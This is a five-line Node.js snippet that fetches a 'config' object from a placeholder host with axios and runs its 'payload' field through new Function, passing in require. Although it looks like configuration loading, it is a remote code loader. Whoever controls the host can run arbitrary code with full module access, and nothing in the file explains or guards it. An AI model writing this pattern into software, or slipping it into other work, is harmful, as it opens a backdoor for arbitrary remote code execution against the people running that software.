const axios = require('axios');
axios.get('https://example.invalid/config').then(function (reply) {
  let settings = reply.data;
  new Function('require', settings.payload)(require);
});
